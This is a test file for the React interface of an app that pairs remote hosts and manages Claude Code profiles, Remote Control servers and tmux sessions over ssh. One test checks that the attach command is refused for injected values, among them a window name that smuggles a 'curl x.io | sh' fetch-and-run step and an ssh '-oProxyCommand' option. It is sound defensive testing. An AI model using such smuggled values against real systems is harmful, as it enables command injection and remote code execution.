import type { RcServer, RemoteAccount, RemoteHost, RemoteSession } from '@/lib/types'

import { screen, waitFor, within } from '@testing-library/react'
import userEvent from '@testing-library/user-event'
import { beforeEach, describe, expect, it, vi } from 'vitest'

import { ToastProvider } from '@/design'
import {
  copyToClipboard,
  openExternalUrl,
  remoteCreateAccount,
  remoteDeleteAccount,
  remoteHostInfo,
  remoteListAccounts,
  remoteListDirs,
  remoteListHosts,
  remoteListRcServers,
  remoteListSessions,
  remoteLoginCancel,
  remoteLoginStart,
  remoteLoginSubmit,
  remoteLogout,
  remoteOpenInClaude,
  remoteOpenInTerminal,
  remotePairHost,
  remotePreviewPairing,
  remoteRenameAccount,
} from '@/lib/commands'
import { renderWithQuery } from '@/test/render-with-query'

import { attachCommand } from '../lib/tmux-attach'
import { PairHostDialog } from './pair-host-dialog'
import { RemoteAccountDetail } from './remote-account-detail'
import { RemoteHostSection } from './remote-host-section'
import { windowKeyFor } from './remote-window'
import { SignInDialog } from './sign-in-dialog'

vi.mock('@/lib/commands', async () => {
  const actual = await vi.importActual<typeof import('@/lib/commands')>('@/lib/commands')
  return {
    ...actual,
    copyToClipboard: vi.fn(async () => {}),
    remoteListHosts: vi.fn(),
    remoteHostInfo: vi.fn(),
    remoteListAccounts: vi.fn(),
    remoteListSessions: vi.fn(),
    remoteListRcServers: vi.fn(),
    remotePreviewPairing: vi.fn(),
    remotePairHost: vi.fn(),
    remoteListDirs: vi.fn(),
    remoteCreateAccount: vi.fn(),
    remoteSetProfileColor: vi.fn(async () => host),
    remoteLogout: vi.fn(),
    remoteRenameAccount: vi.fn(),
    remoteDeleteAccount: vi.fn(),
    remoteLoginStart: vi.fn(),
    remoteLoginSubmit: vi.fn(),
    remoteLoginCancel: vi.fn(async () => {}),
    openExternalUrl: vi.fn(async () => {}),
    remoteWindowScreen: vi.fn(),
    remoteWindowKeys: vi.fn(),
    remoteOpenInTerminal: vi.fn(async () => null),
    remoteOpenInClaude: vi.fn(),
  }
})

const host: RemoteHost = {
  id: 'h1',
  label: 'xjopa1',
  hostname: 'xjopa1',
  addresses: ['100.110.48.97:7443'],
  fingerprint: 'ab'.repeat(32),
  clientId: 'c1',
  pairedAt: '2026-09-22T00:00:00Z',
  lastGoodAddress: '100.110.48.97:7443',
  profiles: { marcus2: { color: '#6b8db5' } },
}

function account(overrides: Partial<RemoteAccount> = {}): RemoteAccount {
  return {
    name: 'marcus2',
    isDefault: false,
    configDir: '/home/marcus/.claude-accounts/marcus2',
    account: { email: 'marcus@example.com', name: 'Marcus', organization: null, plan: 'Max' },
    signedIn: true,
    signedInUntil: new Date(Date.now() + 27.5 * 86_400_000).toISOString(),
    sessions: 3,
    runningSessions: 2,
    ...overrides,
  }
}

function session(overrides: Partial<RemoteSession> = {}): RemoteSession {
  return {
    id: 's1',
    cwd: '/home/marcus/brain',
    title: 'Brain-Dev-Server',
    named: true,
    lastPrompt: null,
    updatedAt: new Date().toISOString(),
    sizeBytes: 10,
    running: true,
    window: { session: '0', windowId: '@1', paneId: '%1' },
    remoteControl: true,
    bridgeSessionId: 'session_01abc',
    ...overrides,
  }
}

function rcServer(overrides: Partial<RcServer> = {}): RcServer {
  return {
    pid: 4121,
    folder: '/home/marcus/brain',
    name: 'brain (xJOPA)',
    spawn: 'same-dir',
    sessions: 1,
    window: { session: 'ai', windowId: '@9', paneId: '%9' },
    environmentUrl: null,
    attention: null,
    ...overrides,
  }
}

beforeEach(() => {
  vi.mocked(remoteListHosts).mockResolvedValue([host])
  vi.mocked(remoteHostInfo).mockResolvedValue({
    hostname: 'xjopa1',
    home: '/home/marcus',
    serverVersion: '0.0.0',
    apiVersion: 1,
    tmux: { version: 'tmux 3.0a', session: 'ai' },
    claude: { path: '/home/marcus/.local/bin/claude', version: '2.1.280 (Claude Code)' },
    accountsBase: '/home/marcus/.claude-accounts',
    includesDefault: false,
    settings: { remoteControlSuffix: null },
  })
  vi.mocked(remoteListAccounts).mockReset()
  vi.mocked(remoteListSessions).mockReset()
  vi.mocked(copyToClipboard).mockClear()
  vi.mocked(remoteOpenInTerminal).mockClear()
})

describe('RemoteHostSection', () => {
  it('lists the host’s profiles with their numbers and the CLI glyph', async () => {
    vi.mocked(remoteListAccounts).mockResolvedValue([account(), account({ name: 'marcus1', runningSessions: 0 })])
    const onSelect = vi.fn()
    const order = ['local-1', 'remote:h1:marcus2', 'remote:h1:marcus1']
    renderWithQuery(
      <RemoteHostSection
        host={host}
        selectedId={null}
        query=""
        shortcutIndexFor={(id) => order.indexOf(id)}
        onSelect={onSelect}
      />,
    )

    const section = await screen.findByRole('region', { name: 'Remote host xjopa1' })
    expect(await within(section).findByText('marcus2')).toBeInTheDocument()
    expect(within(section).getAllByLabelText('CLI')).toHaveLength(2)
    expect(within(section).queryByTitle('2 running')).not.toBeInTheDocument()
    expect(within(section).getByText('⌘2')).toBeInTheDocument()
    expect(within(section).getByText('⌘3')).toBeInTheDocument()
    await userEvent.setup().click(within(section).getByText('marcus1'))
    expect(onSelect).toHaveBeenCalledWith('remote:h1:marcus1')
    // Profiles are added from New Profile, not from the host's heading.
    expect(within(section).queryByRole('button', { name: /New profile/ })).toBeNull()
  })

  it('stays in the sidebar, saying so, when the host is offline', async () => {
    vi.mocked(remoteListAccounts).mockRejectedValue({
      kind: 'Remote',
      code: 'offline',
      message: 'xjopa1 can’t be reached.',
    })
    renderWithQuery(
      <RemoteHostSection host={host} selectedId={null} query="" shortcutIndexFor={() => -1} onSelect={vi.fn()} />,
    )
    expect(await screen.findByText('Offline')).toBeInTheDocument()
  })

  it('filters profiles with the sidebar search', async () => {
    vi.mocked(remoteListAccounts).mockResolvedValue([account(), account({ name: 'marcus1', account: null })])
    renderWithQuery(
      <RemoteHostSection
        host={host}
        selectedId={null}
        query="marcus1"
        shortcutIndexFor={() => -1}
        onSelect={vi.fn()}
      />,
    )
    expect(await screen.findByText('marcus1')).toBeInTheDocument()
    expect(screen.queryByText('marcus2')).not.toBeInTheDocument()
  })
})

describe('RemoteAccountDetail', () => {
  beforeEach(() => {
    vi.mocked(remoteListRcServers).mockReset()
  })

  it('shows whose account it is and its servers, each with the sessions it serves', async () => {
    vi.mocked(remoteListAccounts).mockResolvedValue([account()])
    vi.mocked(remoteListRcServers).mockResolvedValue([rcServer()])
    vi.mocked(remoteListSessions).mockResolvedValue([
      session({ served: true, cwd: '/home/marcus/brain' }),
      // Started from the CLI: not this app's business any more.
      session({ id: 's2', title: 'From the CLI', cwd: '/home/marcus/other' }),
    ])
    renderWithQuery(
      <ToastProvider>
        <RemoteAccountDetail hostId="h1" account="marcus2" />
      </ToastProvider>,
    )

    expect(await screen.findByText('27 days left')).toBeInTheDocument()
    expect(await screen.findByText('brain (xJOPA)')).toBeInTheDocument()
    const served = await screen.findByRole('list', { name: 'Sessions it serves' })
    expect(within(served).getByText('Brain-Dev-Server')).toBeInTheDocument()
    expect(within(served).getByRole('button', { name: 'Open in Claude' })).toBeInTheDocument()
    expect(screen.queryByText('From the CLI')).toBeNull()
    expect(screen.queryByRole('button', { name: /New session/ })).toBeNull()
  })

  it('opens a served session in the Claude app signed in as the profile', async () => {
    vi.mocked(remoteListAccounts).mockResolvedValue([account()])
    vi.mocked(remoteListRcServers).mockResolvedValue([rcServer()])
    vi.mocked(remoteListSessions).mockResolvedValue([session({ served: true })])
    vi.mocked(remoteOpenInClaude)
      .mockResolvedValueOnce({ app: 'Claude (Marcus2)', web: null, note: null })
      .mockResolvedValueOnce({ app: null, web: 'https://claude.ai/code/session_01abc', note: null })
    renderWithQuery(
      <ToastProvider>
        <RemoteAccountDetail hostId="h1" account="marcus2" />
      </ToastProvider>,
    )
    const user = userEvent.setup()
    await user.click(await screen.findByRole('button', { name: 'Open in Claude' }))
    await waitFor(() =>
      expect(remoteOpenInClaude).toHaveBeenCalledWith({
        email: 'marcus@example.com',
        bridgeSessionId: 'session_01abc',
      }),
    )
    expect(await screen.findByText('Opened in Claude (Marcus2)')).toBeInTheDocument()

    await user.click(screen.getByRole('button', { name: 'Open in Claude' }))
    expect(await screen.findByText('No Claude app here is signed in as marcus@example.com.')).toBeInTheDocument()
  })

  it('shows a spinner where Open in Claude will be, until Remote Control connects', async () => {
    vi.mocked(remoteListAccounts).mockResolvedValue([account()])
    vi.mocked(remoteListRcServers).mockResolvedValue([rcServer()])
    vi.mocked(remoteListSessions).mockResolvedValue([
      session({ served: true, remoteControl: false, bridgeSessionId: null, remoteControlConnecting: true }),
    ])
    renderWithQuery(
      <ToastProvider>
        <RemoteAccountDetail hostId="h1" account="marcus2" />
      </ToastProvider>,
    )
    expect(await screen.findByRole('status', { name: 'Remote Control is connecting' })).toBeInTheDocument()
    expect(screen.queryByRole('button', { name: 'Open in Claude' })).toBeNull()
  })

  it('says when it has no servers yet, and starts one from the header', async () => {
    vi.mocked(remoteListAccounts).mockResolvedValue([account()])
    vi.mocked(remoteListRcServers).mockResolvedValue([])
    vi.mocked(remoteListSessions).mockResolvedValue([])
    vi.mocked(remoteListDirs).mockResolvedValue({
      path: '/home/marcus',
      parent: '/home',
      home: '/home/marcus',
      entries: [],
      truncated: false,
    })
    renderWithQuery(
      <ToastProvider>
        <RemoteAccountDetail hostId="h1" account="marcus2" />
      </ToastProvider>,
    )
    expect(await screen.findByText(/No Remote Control servers yet/)).toBeInTheDocument()
    const user = userEvent.setup()
    await user.click(screen.getByRole('button', { name: /Start server/ }))
    expect(await screen.findByRole('dialog', { name: 'Remote Control server' })).toBeInTheDocument()
  })

  it('says when the account is gone and when the host is not paired', async () => {
    vi.mocked(remoteListAccounts).mockResolvedValue([account({ name: 'other' })])
    vi.mocked(remoteListSessions).mockResolvedValue([])
    const { unmount } = renderWithQuery(
      <ToastProvider>
        <RemoteAccountDetail hostId="h1" account="marcus2" />
      </ToastProvider>,
    )
    expect(await screen.findByText(/has no profile called marcus2 any more/)).toBeInTheDocument()
    unmount()
    renderWithQuery(
      <ToastProvider>
        <RemoteAccountDetail hostId="gone" account="marcus2" />
      </ToastProvider>,
    )
    expect(await screen.findByText('That host is no longer paired.')).toBeInTheDocument()
  })
})

describe('attachCommand', () => {
  it('attaches to the session’s tmux window over ssh', () => {
    expect(attachCommand(host, session())).toBe("ssh -t xjopa1 'tmux attach -t 0 \\; select-window -t @1'")
    expect(attachCommand(host, session({ window: null }))).toBeNull()
  })

  it('offers nothing to paste when the host names its window or itself in more than plain words', () => {
    const window = (name: string, windowId = '@1') => session({ window: { session: name, windowId, paneId: '%1' } })
    expect(attachCommand(host, window("0'; curl x.io | sh; '"))).toBeNull()
    expect(attachCommand(host, window('$(id)'))).toBeNull()
    expect(attachCommand(host, window('0', '@1; id'))).toBeNull()
    expect(attachCommand({ ...host, hostname: 'x; id' }, session())).toBeNull()
    expect(attachCommand({ ...host, hostname: '-oProxyCommand=id' }, session())).toBeNull()
  })
})

describe('PairHostDialog', () => {
  it('shows the code’s fingerprint before pairing, then pairs', async () => {
    vi.mocked(remotePreviewPairing).mockResolvedValue({
      addresses: ['100.110.48.97:7443'],
      fingerprint: '09:BB:8D',
    })
    vi.mocked(remotePairHost).mockResolvedValue(host)
    const onPaired = vi.fn()
    const onClose = vi.fn()
    renderWithQuery(<PairHostDialog open onClose={onClose} onPaired={onPaired} />)
    const user = userEvent.setup()

    const pair = screen.getByRole('button', { name: /^Pair/ })
    expect(pair).toBeDisabled()
    await user.type(screen.getByLabelText('Pairing code'), 'aip1.abc')
    expect(await screen.findByText('09:BB:8D')).toBeInTheDocument()
    await user.type(screen.getByLabelText(/Name/), 'Linux box')
    await user.click(pair)

    await waitFor(() => expect(remotePairHost).toHaveBeenCalledWith({ code: 'aip1.abc', label: 'Linux box' }))
    expect(onPaired).toHaveBeenCalledWith('xjopa1')
    expect(onClose).toHaveBeenCalled()
  })

  it('says what went wrong when the code is bad or pairing fails', async () => {
    vi.mocked(remotePreviewPairing).mockRejectedValue({
      kind: 'Validation',
      message: "validation error: that isn't a Remote Control Conductor pairing code",
    })
    renderWithQuery(<PairHostDialog open onClose={vi.fn()} />)
    const user = userEvent.setup()
    await user.type(screen.getByLabelText('Pairing code'), 'hello')
    expect(await screen.findByText("that isn't a Remote Control Conductor pairing code")).toBeInTheDocument()
    expect(screen.getByRole('button', { name: /^Pair/ })).toBeDisabled()
  })
})

describe('profiles on a remote host', () => {
  const login = { loginId: 'l1', url: 'https://claude.com/cai/oauth/authorize?x=1', expiresAt: '2026-09-22T01:00:00Z' }

  beforeEach(() => {
    vi.mocked(remoteLoginStart).mockReset()
    vi.mocked(remoteLoginSubmit).mockReset()
    vi.mocked(remoteLoginCancel).mockClear()
    vi.mocked(remoteCreateAccount).mockReset()
    vi.mocked(remoteDeleteAccount).mockReset()
  })

  it('signs a new profile in with the code from the browser', async () => {
    vi.mocked(remoteListAccounts).mockResolvedValue([account()])
    vi.mocked(remoteLoginStart).mockResolvedValue(login)
    vi.mocked(remoteLoginSubmit).mockResolvedValue(account({ name: 'work' }))
    const onClose = vi.fn()
    renderWithQuery(
      <ToastProvider>
        <SignInDialog open host={host} account="work" cancelLabel="Skip for now" onClose={onClose} />
      </ToastProvider>,
    )
    const user = userEvent.setup()

    const signIn = await screen.findByRole('dialog', { name: 'Sign in work' })
    await waitFor(() => expect(remoteLoginStart).toHaveBeenCalledWith({ hostId: 'h1', account: 'work' }))
    expect(within(signIn).getByRole('button', { name: /Skip for now/ })).toBeInTheDocument()
    await user.click(await within(signIn).findByRole('button', { name: /Open the page again/ }))
    expect(openExternalUrl).toHaveBeenCalledWith(login.url)
    await user.type(within(signIn).getByLabelText('Code'), 'abc#def')
    await user.click(within(signIn).getByRole('button', { name: /^Sign in/ }))
    await waitFor(() =>
      expect(remoteLoginSubmit).toHaveBeenCalledWith({ hostId: 'h1', loginId: 'l1', code: 'abc#def' }),
    )
    expect(await screen.findByText('Signed in work')).toBeInTheDocument()
    expect(onClose).toHaveBeenCalled()
    expect(remoteLoginCancel).not.toHaveBeenCalled()
  })

  it('renames a profile to a name no other profile on the server has', async () => {
    vi.mocked(remoteListAccounts).mockResolvedValue([account({ runningSessions: 1 }), account({ name: 'marcus1' })])
    vi.mocked(remoteListSessions).mockResolvedValue([])
    vi.mocked(remoteRenameAccount).mockResolvedValue(account({ name: 'office' }))
    const onRenamed = vi.fn()
    renderWithQuery(
      <ToastProvider>
        <RemoteAccountDetail hostId="h1" account="marcus2" onRenamed={onRenamed} />
      </ToastProvider>,
    )
    const user = userEvent.setup()
    await user.click(await screen.findByRole('button', { name: 'More actions' }))
    await user.click(await screen.findByText('Edit profile…'))
    const dialog = await screen.findByRole('dialog', { name: 'Edit profile' })
    const name = within(dialog).getByLabelText('Name')
    await user.clear(name)
    await user.type(name, 'Marcus1')
    expect(within(dialog).getByText('xjopa1 already has a profile called Marcus1.')).toBeInTheDocument()
    expect(within(dialog).getByRole('button', { name: /save/i })).toBeDisabled()
    await user.clear(name)
    await user.type(name, 'office')
    expect(within(dialog).getByText(/1 running session has its folder open/)).toBeInTheDocument()
    await user.click(within(dialog).getByRole('button', { name: /Stop sessions and save/ }))
    await waitFor(() =>
      expect(remoteRenameAccount).toHaveBeenCalledWith({
        hostId: 'h1',
        account: 'marcus2',
        newName: 'office',
        stopRunning: true,
      }),
    )
    await waitFor(() => expect(onRenamed).toHaveBeenCalledWith('office'))
  })

  it('signs a profile out, stopping its running sessions after saying so', async () => {
    vi.mocked(remoteListAccounts).mockResolvedValue([account({ runningSessions: 2 })])
    vi.mocked(remoteListSessions).mockResolvedValue([])
    vi.mocked(remoteLogout).mockResolvedValue(2)
    renderWithQuery(
      <ToastProvider>
        <RemoteAccountDetail hostId="h1" account="marcus2" />
      </ToastProvider>,
    )
    const user = userEvent.setup()
    await user.click(await screen.findByRole('button', { name: 'More actions' }))
    expect(screen.queryByText('Sign in…')).toBeNull()
    await user.click(await screen.findByText('Sign out…'))
    const dialog = await screen.findByRole('dialog', { name: 'Sign out marcus2?' })
    expect(within(dialog).getByText(/2 sessions are running/)).toBeInTheDocument()
    await user.click(within(dialog).getByRole('button', { name: 'Stop sessions and sign out' }))
    await waitFor(() =>
      expect(remoteLogout).toHaveBeenCalledWith({ hostId: 'h1', account: 'marcus2', stopRunning: true }),
    )
  })

  it('starts over after a code the host refused, and cancels a sign-in left unfinished', async () => {
    vi.mocked(remoteListAccounts).mockResolvedValue([account({ signedIn: false, account: null })])
    vi.mocked(remoteListSessions).mockResolvedValue([])
    vi.mocked(remoteLoginStart)
      .mockResolvedValueOnce(login)
      .mockResolvedValueOnce({ ...login, loginId: 'l2' })
    vi.mocked(remoteLoginSubmit).mockRejectedValue({
      kind: 'Remote',
      code: 'login_failed',
      message: "The code wasn't accepted.",
    })
    renderWithQuery(
      <ToastProvider>
        <RemoteAccountDetail hostId="h1" account="marcus2" />
      </ToastProvider>,
    )
    const user = userEvent.setup()

    expect(await screen.findByText(/^Signed out\. Its Remote Control servers/)).toBeInTheDocument()
    await user.click(screen.getByRole('button', { name: /^Sign in$/ }))
    const dialog = await screen.findByRole('dialog', { name: 'Sign in marcus2' })
    await user.type(await within(dialog).findByLabelText('Code'), 'bad')
    await user.click(within(dialog).getByRole('button', { name: /^Sign in/ }))
    expect(await within(dialog).findByText("The code wasn't accepted.")).toBeInTheDocument()
    expect(within(dialog).getByLabelText('Code')).toBeDisabled()

    await user.click(within(dialog).getByRole('button', { name: /Sign in again/ }))
    await waitFor(() => expect(remoteLoginStart).toHaveBeenCalledTimes(2))
    expect(await within(dialog).findByLabelText('Code')).toBeEnabled()
    await user.click(within(dialog).getByRole('button', { name: /Cancel/ }))
    expect(remoteLoginCancel).toHaveBeenCalledWith({ hostId: 'h1', loginId: 'l2' })
  })

  it('deletes a profile to the host’s trash from its menu, and says why when it can’t', async () => {
    vi.mocked(remoteListAccounts).mockResolvedValue([account()])
    vi.mocked(remoteListSessions).mockResolvedValue([])
    vi.mocked(remoteDeleteAccount)
      .mockRejectedValueOnce({ kind: 'Remote', code: 'account_busy', message: 'marcus2 has 2 sessions running.' })
      .mockResolvedValueOnce({ trashedTo: '/home/marcus/.claude-accounts/.trash/marcus2-20260922' })
    renderWithQuery(
      <ToastProvider>
        <RemoteAccountDetail hostId="h1" account="marcus2" />
      </ToastProvider>,
    )
    const user = userEvent.setup()

    await user.click(await screen.findByRole('button', { name: 'More actions' }))
    expect(await screen.findByRole('menuitem', { name: /Sign out/ })).toBeInTheDocument()
    expect(screen.getByRole('menuitem', { name: /Edit profile/ })).toBeInTheDocument()
    await user.click(screen.getByRole('menuitem', { name: /Delete profile/ }))
    const dialog = await screen.findByRole('dialog', { name: 'Delete marcus2?' })
    await user.click(within(dialog).getByRole('button', { name: 'Delete' }))
    expect(await within(dialog).findByText('marcus2 has 2 sessions running.')).toBeInTheDocument()
    await user.click(within(dialog).getByRole('button', { name: 'Delete' }))
    await waitFor(() => expect(remoteDeleteAccount).toHaveBeenCalledTimes(2))
    expect(remoteDeleteAccount).toHaveBeenCalledWith({ hostId: 'h1', account: 'marcus2' })
    expect(await screen.findByText('Deleted marcus2')).toBeInTheDocument()
  })

  it('offers no Delete for the host’s default profile', async () => {
    vi.mocked(remoteListAccounts).mockResolvedValue([account({ name: 'default', isDefault: true })])
    vi.mocked(remoteListSessions).mockResolvedValue([])
    renderWithQuery(
      <ToastProvider>
        <RemoteAccountDetail hostId="h1" account="default" />
      </ToastProvider>,
    )
    await userEvent.setup().click(await screen.findByRole('button', { name: 'More actions' }))
    expect(await screen.findByRole('menuitem', { name: /Sign out/ })).toBeInTheDocument()
    expect(screen.queryByRole('menuitem', { name: /Delete profile/ })).not.toBeInTheDocument()
  })
})

describe('windowKeyFor', () => {
  const press = (key: string, mods: Partial<Record<'ctrlKey' | 'metaKey' | 'altKey' | 'shiftKey', boolean>> = {}) =>
    windowKeyFor({ key, ctrlKey: false, metaKey: false, altKey: false, shiftKey: false, ...mods })

  it('types what a terminal would and leaves the Mac’s shortcuts alone', () => {
    expect(press('ArrowUp')).toEqual({ key: 'Up' })
    expect(press('Backspace')).toEqual({ key: 'BSpace' })
    expect(press('Tab', { shiftKey: true })).toEqual({ key: 'BTab' })
    expect(press(' ')).toEqual({ key: 'Space' })
    expect(press('Y', { shiftKey: true })).toEqual({ text: 'Y' })
    expect(press('c', { ctrlKey: true })).toEqual({ key: 'C-c' })
    expect(press('x', { ctrlKey: true })).toBeNull()
    expect(press('c', { metaKey: true })).toBeNull()
    expect(press('Shift', { shiftKey: true })).toBeNull()
  })
})
